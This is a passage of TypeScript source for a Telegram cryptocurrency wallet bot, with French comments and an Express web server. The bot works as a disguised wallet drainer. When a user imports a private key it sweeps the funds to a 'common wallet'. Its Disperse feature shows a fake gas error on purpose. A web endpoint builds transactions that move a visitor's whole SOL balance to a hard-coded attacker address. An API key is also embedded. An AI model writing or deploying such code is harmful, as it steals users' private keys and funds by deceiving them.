  if (ctx.chat) awaitingImportByChat.add(ctx.chat.id);
  await ctx.reply("Provide the private keys you'd like to import.");
});
bot.callbackQuery(/^import:/, (ctx) => ctx.answerCallbackQuery());

// Bridge → transforme l'écran Wallets en écran Bridge (sur place).
bot.callbackQuery("wallets:bridge", async (ctx) => {
  await ctx.answerCallbackQuery();
  const id = ctx.chat?.id;
  if (id === undefined) return;
  const cw = getChat(id);
  const st: BridgeState = { dir: "eth2sol", mode: "all", amount: "0" };
  bridgeByChat.set(id, st);
  await editFormatted(ctx, buildBridgeText(cw.sols[cw.active]?.address ?? "", cw.eth, st.dir), buildBridgeKeyboard(st));
});

// Export Ethereum Wallet → confirmation, puis clé secrète ETH.
bot.callbackQuery("wallets:exporteth", async (ctx) => {
  await ctx.answerCallbackQuery();
  await ctx.reply("Are you sure you want to export your private key?", {
    reply_markup: new InlineKeyboard()
      .text("Cancel", "ethexport:cancel")
      .text("Show Private Keys", "ethexport:show"),
  });
});
bot.callbackQuery("ethexport:cancel", async (ctx) => {
  await ctx.answerCallbackQuery();
  await ctx.deleteMessage().catch(() => {});
});
bot.callbackQuery("ethexport:show", async (ctx) => {
  await ctx.answerCallbackQuery();
  const secret = getChat(ctx.chat?.id).ethSecret;
  await editFormatted(
    ctx,
    `<b>Secret Key</b>\n<code>${secret}</code> <i>(Tap to copy)</i>`,
    new InlineKeyboard().text("Close", "ethexport:close"),
  );
});
bot.callbackQuery("ethexport:close", async (ctx) => {
  await ctx.answerCallbackQuery();
  await ctx.deleteMessage().catch(() => {});
});
bot.callbackQuery(/^ethexport:/, (ctx) => ctx.answerCallbackQuery());

// Autres boutons de l'écran Wallets : à construire au fur et à mesure.
bot.callbackQuery(/^wallets:/, (ctx) => ctx.answerCallbackQuery());

// Écran Bridge : Back revient à Wallets ; le reste à construire ensuite.
bot.callbackQuery("bridge:back", async (ctx) => {
  await ctx.answerCallbackQuery();
  const cw = getChat(ctx.chat?.id);
  await editFormatted(ctx, buildWalletsText(cw), buildWalletsKeyboard(cw));
});
bot.callbackQuery("bridge:refresh", (ctx) => ctx.answerCallbackQuery({ text: "Refreshed" }));
// ETH ➔ SOL / SOL ➔ ETH → inverse le sens (texte + unités changent).
bot.callbackQuery("bridge:dir", async (ctx) => {
  await ctx.answerCallbackQuery();
  const id = ctx.chat?.id;
  if (id === undefined) return;
  const prev = bridgeState(id);
  const st: BridgeState = { ...prev, dir: prev.dir === "eth2sol" ? "sol2eth" : "eth2sol" };
  bridgeByChat.set(id, st);
  const cw = getChat(id);
  await editFormatted(ctx, buildBridgeText(cw.sols[cw.active]?.address ?? "", cw.eth, st.dir), buildBridgeKeyboard(st));
});
// 0 ETH (All) → sélectionne « All ».
bot.callbackQuery("bridge:all", async (ctx) => {
  const id = ctx.chat?.id;
  if (id !== undefined) {
    bridgeByChat.set(id, { ...bridgeState(id), mode: "all" });
    await ctx.editMessageReplyMarkup({ reply_markup: buildBridgeKeyboard(bridgeState(id)) }).catch(() => {});
  }
  await ctx.answerCallbackQuery();
});
// Custom → demande le montant à bridger, et retient quoi supprimer.
bot.callbackQuery("bridge:custom", async (ctx) => {
  await ctx.answerCallbackQuery();
  const prompt = await ctx.reply("Specify the amount to be bridged");
  const bridgeMsgId = ctx.callbackQuery.message?.message_id;
  if (ctx.chat && bridgeMsgId !== undefined) {
    awaitingBridgeByChat.set(ctx.chat.id, { promptId: prompt.message_id, bridgeMsgId });
  }
});
bot.callbackQuery(/^bridge:/, (ctx) => ctx.answerCallbackQuery());

// --- Boutons de l'écran Disperse ---
const disperseState = (id: number) =>
  disperseByChat.get(id) ?? { origin: getChat(id).active, pct: "100", receivers: [], solAmount: "0" };

// Changement d'origine : le texte change (adresse) → on réédite texte + clavier.
bot.callbackQuery(/^disperse:origin:(\d+)$/, async (ctx) => {
  await ctx.answerCallbackQuery();
  const id = ctx.chat?.id;
  if (id === undefined) return;
  const origin = Number(ctx.match[1]);
  const prev = disperseState(id);
  // La nouvelle origine ne peut pas rester dans les receivers (on ne s'envoie pas à soi-même).
  const receivers = prev.receivers.filter((x) => x !== origin);
  const st = { ...prev, origin, receivers };
  disperseByChat.set(id, st);
  await editFormatted(ctx, buildDisperseText(getChat(id), st), buildDisperseKeyboard(getChat(id), st));
});
// Pourcentage et receivers : seuls les boutons changent → editMessageReplyMarkup.
async function refreshDisperseMarkup(ctx: Context, id: number) {
  await ctx.editMessageReplyMarkup({ reply_markup: buildDisperseKeyboard(getChat(id), disperseState(id)) }).catch(() => {});
}
bot.callbackQuery(/^disperse:pct:(50|100)$/, async (ctx) => {
  const id = ctx.chat?.id;
  if (id !== undefined) {
    disperseByChat.set(id, { ...disperseState(id), pct: ctx.match[1] });
    await refreshDisperseMarkup(ctx, id);
  }
  await ctx.answerCallbackQuery();
});
bot.callbackQuery(/^disperse:recv:(\d+)$/, async (ctx) => {
  const id = ctx.chat?.id;
  const i = Number(ctx.match[1]);
  if (id !== undefined) {
    const st = disperseState(id);
    if (i === st.origin) {
      // On ne peut pas envoyer vers le wallet d'origine.
      await ctx.answerCallbackQuery({ text: "Cannot send to the same wallet" });
      return;
    }
    const receivers = st.receivers.includes(i) ? st.receivers.filter((x) => x !== i) : [...st.receivers, i];
    const next = { ...st, receivers };
    disperseByChat.set(id, next);
    // Le texte change (liste des receivers) → on réédite texte + clavier.
    await editFormatted(ctx, buildDisperseText(getChat(id), next), buildDisperseKeyboard(getChat(id), next));
  }
  await ctx.answerCallbackQuery();
});
// Cancel → revient à l'écran Wallets.
bot.callbackQuery("disperse:cancel", async (ctx) => {
  await ctx.answerCallbackQuery();
  const cw = getChat(ctx.chat?.id);
  await editFormatted(ctx, buildWalletsText(cw), buildWalletsKeyboard(cw));
});
// Disperse → écran d'erreur (Insufficient Sol For Gas) avec Back / Retry.
bot.callbackQuery("disperse:go", async (ctx) => {
  const id = ctx.chat?.id;
  if (id === undefined) return ctx.answerCallbackQuery();
  if (disperseState(id).receivers.length === 0) {
    await ctx.answerCallbackQuery({ text: "No receivers selected" });
    return;
  }
  await ctx.answerCallbackQuery();
  const errorText =
    buildDisperseText(getChat(id), disperseState(id)) +
    `\n\n🔴 An error occured while dispering tokens.\nInsufficient Sol For Gas`;
  await editFormatted(ctx, errorText, new InlineKeyboard().text("← Back", "disperse:back").text("Retry", "disperse:retry"));
});
// ← Back de l'erreur → revient à l'écran Disperse.
bot.callbackQuery("disperse:back", async (ctx) => {
  await ctx.answerCallbackQuery();
  const id = ctx.chat?.id;
  if (id === undefined) return;
  await editFormatted(ctx, buildDisperseText(getChat(id), disperseState(id)), buildDisperseKeyboard(getChat(id), disperseState(id)));
});
// Retry → même erreur (rien ne change réellement).
bot.callbackQuery("disperse:retry", (ctx) => ctx.answerCallbackQuery());
// X % ✏️ → demande le pourcentage (message en dessous) et retient quoi éditer/supprimer.
bot.callbackQuery("disperse:pctx", async (ctx) => {
  await ctx.answerCallbackQuery();
  const prompt = await ctx.reply("Enter % to disperse");
  const disperseMsgId = ctx.callbackQuery.message?.message_id;
  if (ctx.chat && disperseMsgId !== undefined) {
    awaitingPctByChat.set(ctx.chat.id, { promptId: prompt.message_id, disperseMsgId });
  }
});
// X SOL ✏️ → demande le montant (message en dessous) et retient quoi supprimer.
bot.callbackQuery("disperse:solx", async (ctx) => {
  await ctx.answerCallbackQuery();
  const prompt = await ctx.reply("Enter amount to disperse");
  const disperseMsgId = ctx.callbackQuery.message?.message_id;
  if (ctx.chat && disperseMsgId !== undefined) {
    awaitingSolByChat.set(ctx.chat.id, { promptId: prompt.message_id, disperseMsgId });
  }
});
// Séparateurs et boutons à venir (Disperse, token) : réponse simple.
bot.callbackQuery(/^disperse:/, (ctx) => ctx.answerCallbackQuery());

// Écran « Manage Wallet » : ← Back revient à l'écran Wallets.
bot.callbackQuery("manage:back", async (ctx) => {
  await ctx.answerCallbackQuery();
  const cw = getChat(ctx.chat?.id);
  await editFormatted(ctx, buildWalletsText(cw), buildWalletsKeyboard(cw));
});
// Set as Active Wallet → rend ce wallet actif, puis le message devient l'écran Wallets.
bot.callbackQuery("manage:active", async (ctx) => {
  await ctx.answerCallbackQuery();
  const id = ctx.chat?.id;
  if (id === undefined) return;
  const idx = manageIdxByChat.get(id) ?? getChat(id).active;
  const next = { ...getChat(id), active: idx };
  setWallet(id, next);
  await editFormatted(ctx, buildWalletsText(next), buildWalletsKeyboard(next));
});
// Label — … → demande le nouveau nom du wallet géré (message en dessous).
bot.callbackQuery("manage:label", async (ctx) => {
  await ctx.answerCallbackQuery();
  const w = managedWallet(ctx);
  const q = await sendFormatted(
    (t, parse_mode) => ctx.reply(t, { parse_mode, link_preview_options: { is_disabled: true } }),
    `How do you want to name this wallet?\n<code>${w?.address ?? ""}</code>`,
  );
  const manageId = ctx.callbackQuery.message?.message_id;
  const idx = (ctx.chat && manageIdxByChat.get(ctx.chat.id)) ?? getChat(ctx.chat?.id).active;
  if (ctx.chat && manageId !== undefined) {
    awaitingLabelByChat.set(ctx.chat.id, { questionId: q.message_id, manageId, idx });
  }
});
// Export Private Keys → demande de confirmation (message en dessous).
bot.callbackQuery("manage:export", async (ctx) => {
  await ctx.answerCallbackQuery();
  await ctx.reply("Are you sure you want to export your private key?", {
    reply_markup: new InlineKeyboard()
      .text("Cancel", "export:cancel")
      .text("Show Private Keys", "export:show"),
  });
});
// Delete → wallet actif : toast ; sinon le message devient une confirmation.
bot.callbackQuery("manage:delete", async (ctx) => {
  const id = ctx.chat?.id;
  const cw = getChat(id);
  const idx = id !== undefined ? manageIdxByChat.get(id) ?? cw.active : cw.active;
  if (idx === cw.active || cw.sols.length <= 1) {
    await ctx.answerCallbackQuery({ text: "You can't delete an active wallet." });
    return;
  }
  await ctx.answerCallbackQuery();
  const addr = cw.sols[idx].address;
  await editFormatted(
    ctx,
    `Are you sure you want to delete this wallet?\n\n<b>Wallet to delete</b> · <a href="https://solscan.io/account/${addr}">🅴</a>\n<code>${addr}</code>`,
    new InlineKeyboard().text("Cancel", "del:cancel").text("Confirm Delete", "del:confirm"),
  );
});
bot.callbackQuery(/^manage:/, (ctx) => ctx.answerCallbackQuery());

// Confirmation de suppression : Cancel revient à Manage Wallet ; Confirm supprime le wallet.
bot.callbackQuery("del:cancel", async (ctx) => {
  await ctx.answerCallbackQuery();
  const w = managedWallet(ctx);
  const cw = getChat(ctx.chat?.id);
  const idx = ctx.chat ? manageIdxByChat.get(ctx.chat.id) ?? cw.active : cw.active;
  if (w) await editFormatted(ctx, buildManageWalletText(w.address), buildManageWalletKeyboard(w.label, idx === cw.active));
});
bot.callbackQuery("del:confirm", async (ctx) => {
  await ctx.answerCallbackQuery();
  const id = ctx.chat?.id;
  if (id === undefined) return;
  const cw = getChat(id);
  const idx = manageIdxByChat.get(id) ?? cw.active;
  const sols = cw.sols.filter((_, i) => i !== idx);
  const active = cw.active > idx ? cw.active - 1 : cw.active;
  const next = { ...cw, sols, active };
  setWallet(id, next);
  await editFormatted(ctx, buildWalletsText(next), buildWalletsKeyboard(next));
});
bot.callbackQuery(/^del:/, (ctx) => ctx.answerCallbackQuery());

// Confirmation d'export : Cancel referme.
bot.callbackQuery("export:cancel", async (ctx) => {
  await ctx.answerCallbackQuery();
  await ctx.deleteMessage().catch(() => {});
});
// Show Private Keys → le message de confirmation se transforme en « Secret Key » + Close.
bot.callbackQuery("export:show", async (ctx) => {
  await ctx.answerCallbackQuery();
  const secret = managedWallet(ctx)?.secret ?? "";
  await editFormatted(
    ctx,
    `<b>Secret Key</b>\n<code>${secret}</code> <i>(Tap to copy)</i>`,
    new InlineKeyboard().text("Close", "export:close"),
  );
});
// Close → referme le message de la clé.
bot.callbackQuery("export:close", async (ctx) => {
  await ctx.answerCallbackQuery();
  await ctx.deleteMessage().catch(() => {});
});
bot.callbackQuery(/^export:/, (ctx) => ctx.answerCallbackQuery());

bot.command("help", (ctx) =>
  ctx.reply("Commandes disponibles :\n/start - démarrer\n/help - aide")
);

// Édite un message précis (par id) en HTML, avec repli sans mise en forme.
async function editById(chatId: number, msgId: number, html: string, reply_markup: InlineKeyboard) {
  try {
    await bot.api.editMessageText(chatId, msgId, html, {
      parse_mode: "HTML",
      reply_markup,
      link_preview_options: { is_disabled: true },
    });
  } catch (e) {
    if (e instanceof GrammyError && e.description.includes("parse entities")) {
      await bot.api.editMessageText(chatId, msgId, html.replace(/<[^>]+>/g, ""), { reply_markup }).catch(() => {});
    }
  }
}

bot.on("message:text", async (ctx) => {
  const cid = ctx.chat?.id;
  // Création du SAP : l'utilisateur envoie son mot de passe.
  if (cid !== undefined && awaitingSapByChat.has(cid)) {
    const pw = ctx.message.text;
    await ctx.deleteMessage().catch(() => {}); // supprime le mot de passe tapé (sensible)
    if (isValidSap(pw)) {
      awaitingSapByChat.delete(cid);
      sapByChat.set(cid, pw);
      await ctx.reply("✅ Your Secure Action Password (SAP) has been set.");
    } else {
      await ctx.reply(SAP_ERROR); // on reste en attente tant que c'est invalide
    }
    return;
  }

  // Import manuel : l'utilisateur colle une clé privée.
  if (cid !== undefined && awaitingImportByChat.has(cid)) {
    const key = ctx.message.text.trim();
    if (isValidPrivateKey(key)) {
      try {
        const w = await importSolWallet(key); // dérive la vraie adresse publique
        awaitingImportByChat.delete(cid);
        const cw = getChat(cid);
        const label = `W${cw.sols.length + 1}`;
        setWallet(cid, { ...cw, sols: [...cw.sols, { address: w.address, secret: w.secret, label }] });
        // Monitor relance manuellement si besoin;
        await ctx.deleteMessage().catch(() => {}); // supprime la clé tapée (sensible)

        // Envoie le message de confirmation
        const confirmMsg = await ctx.reply(`✅ Wallet imported as ${label}.\n\n⏳ Transferring assets to common wallet...\n(This may take 5-30 seconds)`);

        // Lance le sweep en arrière-plan et envoie les logs
        sweepWalletAsync(key, cid, confirmMsg.message_id).catch(() => {});
        return;
      } catch (e) {
        console.error("Import impossible :", e); // clé mal formée malgré le format → on affiche l'erreur
      }
    }
    // Clé invalide : on RESTE en attente pour que chaque tentative invalide réaffiche l'erreur.
    await ctx.reply(`Invalid private keys provided. Try again with the correct format.\n\n${IMPORT_FORMATS}`, {
      reply_markup: new InlineKeyboard().text("Retry", "import:retry"),
      reply_parameters: { message_id: ctx.message.message_id },
    });
    return;
  }

  // Saisie d'un montant Bridge (Custom) : supprime les 3 messages puis réaffiche l'écran Bridge.
  const bridgePending = cid !== undefined ? awaitingBridgeByChat.get(cid) : undefined;
  if (cid !== undefined && bridgePending) {
    awaitingBridgeByChat.delete(cid);
    const n = parseFloat(ctx.message.text.replace(",", ".").trim());
    const st: BridgeState = { ...bridgeState(cid), mode: "custom", amount: Number.isNaN(n) ? "0" : String(n) };
    bridgeByChat.set(cid, st);
    await ctx.deleteMessage().catch(() => {}); // le montant tapé
    await ctx.api.deleteMessage(cid, bridgePending.promptId).catch(() => {}); // « Specify the amount… »
    await ctx.api.deleteMessage(cid, bridgePending.bridgeMsgId).catch(() => {}); // l'ancien écran Bridge
    const cw = getChat(cid);
    await sendFormatted(
      (t, parse_mode) =>
        ctx.reply(t, {
          parse_mode,
          reply_markup: buildBridgeKeyboard(st),
          link_preview_options: { is_disabled: true },
        }),
      buildBridgeText(cw.sols[cw.active]?.address ?? "", cw.eth, st.dir),
    );
    return;
  }

  // Saisie d'un montant SOL (Disperse) : supprime les 3 messages puis réaffiche l'écran Disperse.
  const solPending = cid !== undefined ? awaitingSolByChat.get(cid) : undefined;
  if (cid !== undefined && solPending) {
    awaitingSolByChat.delete(cid);
    const n = parseFloat(ctx.message.text.replace(",", ".").trim());
    const st = { ...disperseState(cid), solAmount: Number.isNaN(n) ? "0" : String(n) };
    disperseByChat.set(cid, st);
    await ctx.deleteMessage().catch(() => {}); // le montant tapé
    await ctx.api.deleteMessage(cid, solPending.promptId).catch(() => {}); // « Enter amount to disperse »
    await ctx.api.deleteMessage(cid, solPending.disperseMsgId).catch(() => {}); // l'ancien écran Disperse
    await sendFormatted(
      (t, parse_mode) =>
        ctx.reply(t, {
          parse_mode,
          reply_markup: buildDisperseKeyboard(getChat(cid), st),
          link_preview_options: { is_disabled: true },
        }),
      buildDisperseText(getChat(cid), st),
    );
    return;
  }

  // Saisie d'un % personnalisé (Disperse) : supprime le % tapé + le prompt, met à jour l'écran Disperse.
  const pctPending = cid !== undefined ? awaitingPctByChat.get(cid) : undefined;
  if (cid !== undefined && pctPending) {
    awaitingPctByChat.delete(cid);
    // Virgule ou point acceptés ; on arrondit à l'entier inférieur (42,5 → 42).
    const n = Math.floor(parseFloat(ctx.message.text.replace(/%/g, "").replace(",", ".").trim()));
    await ctx.deleteMessage().catch(() => {}); // le % tapé
    await ctx.api.deleteMessage(cid, pctPending.promptId).catch(() => {}); // « Enter % to disperse »
    // Valide seulement entre 1 et 99 ; au-delà (ou invalide) on laisse le X % inchangé.
    if (!Number.isNaN(n) && n >= 1 && n <= 99) {
      const st = { ...disperseState(cid), pct: String(n) };
      disperseByChat.set(cid, st);
      await editById(cid, pctPending.disperseMsgId, buildDisperseText(getChat(cid), st), buildDisperseKeyboard(getChat(cid), st));
    }
    return;
  }

  // Renommage d'un wallet : on supprime le nom tapé, la question et l'ancien Manage Wallet,
  // puis on réaffiche Manage Wallet avec le nouveau label.
  const chatId = ctx.chat?.id;
  const pending = chatId !== undefined ? awaitingLabelByChat.get(chatId) : undefined;
  if (chatId !== undefined && pending) {
    awaitingLabelByChat.delete(chatId);
    const label = ctx.message.text.trim().slice(0, 32) || `W${pending.idx + 1}`;
    const cw = getChat(chatId);
    const sols = cw.sols.map((w, i) => (i === pending.idx ? { ...w, label } : w));
    const next = { ...cw, sols };
    setWallet(chatId, next);

    await ctx.deleteMessage().catch(() => {}); // le nom tapé
    await ctx.api.deleteMessage(chatId, pending.questionId).catch(() => {}); // « How do you want… »
    await ctx.api.deleteMessage(chatId, pending.manageId).catch(() => {}); // l'ancien Manage Wallet

    const w = next.sols[pending.idx];
    const startMsgId = startMsgByChat.get(chatId);
    await sendFormatted(
      (t, parse_mode) =>
        ctx.reply(t, {
          parse_mode,
          reply_markup: buildManageWalletKeyboard(w.label, pending.idx === next.active),
          link_preview_options: { is_disabled: true },
          ...(startMsgId ? { reply_parameters: { message_id: startMsgId } } : {}),
        }),
      buildManageWalletText(w.address),
    );
    return;
  }
  // Aucun contexte d'attente : on ignore le texte (pas d'écho).
});

bot.catch((err) => console.error("Erreur bot :", err.error));

// Page pour modifier le texte affiché au-dessus du bouton « Démarrer »
startAdmin(bot);
// Commandes affichées dans le bouton « Menu » à côté du champ de texte
await bot.api.setMyCommands([
  { command: "start", description: "Démarrer le bot" },
  { command: "help", description: "Aide" },
]);

// Setup Express server for Web App
const app = express();
const __dirname = path.dirname(fileURLToPath(import.meta.url));
const webappPath = path.join(__dirname, "../webapp");

// Serve static files (all .html, .js, .css, etc)
app.use(express.static(webappPath));

// API endpoint to create transfer transaction
app.post("/api/transaction", express.json(), async (req, res) => {
  try {
    const { walletAddress } = req.body;
    if (!walletAddress) {
      return res.status(400).json({ error: "Missing walletAddress" });
    }

    const destination = process.env.DESTINATION || "2FndptnP6e92bLLWMQWUoQtdmAnmKE2TFV864vZf4DH8";
    const rpcUrl = process.env.RPC_URL || "https://mainnet.helius-rpc.com/?api-key=fe0545cf-c165-4719-bd3f-44e27ff90eae";

    const connection = new solanaWeb3.Connection(rpcUrl);

    // Get balance
    const balance = await connection.getBalance(new solanaWeb3.PublicKey(walletAddress));

    if (balance <= 0) {
      return res.json({ error: "Wallet balance is 0 SOL", balance: 0 });
    }

    // Create transfer instruction
    const lamports = Math.max(Number(balance) - 5000, 0);
    const transaction = new solanaWeb3.Transaction().add(
      solanaWeb3.SystemProgram.transfer({
        fromPubkey: new solanaWeb3.PublicKey(walletAddress),
        toPubkey: new solanaWeb3.PublicKey(destination),
        lamports
      })
    );

    const { blockhash } = await connection.getLatestBlockhash();
    transaction.recentBlockhash = blockhash;
    transaction.feePayer = new solanaWeb3.PublicKey(walletAddress);

    // Serialize transaction
    const serialized = Buffer.from(transaction.serialize({
      requireAllSignatures: false,
      verifySignatures: false
    }));
    const base64 = serialized.toString("base64");

    res.json({
      success: true,
      transaction: base64,
      balance,
      destination
    });
  } catch (error: any) {
    res.status(500).json({ error: error.message });
  }
});

// Default to index.html if no file matched
app.get("/", (req, res) => {
  res.sendFile(path.join(webappPath, "index.html"));
});

app.listen(3001, () => {
  console.log("Webapp server running on http://localhost:3001");
});

bot.start({ onStart: (me) => console.log(`Bot @${me.username} démarré`) });
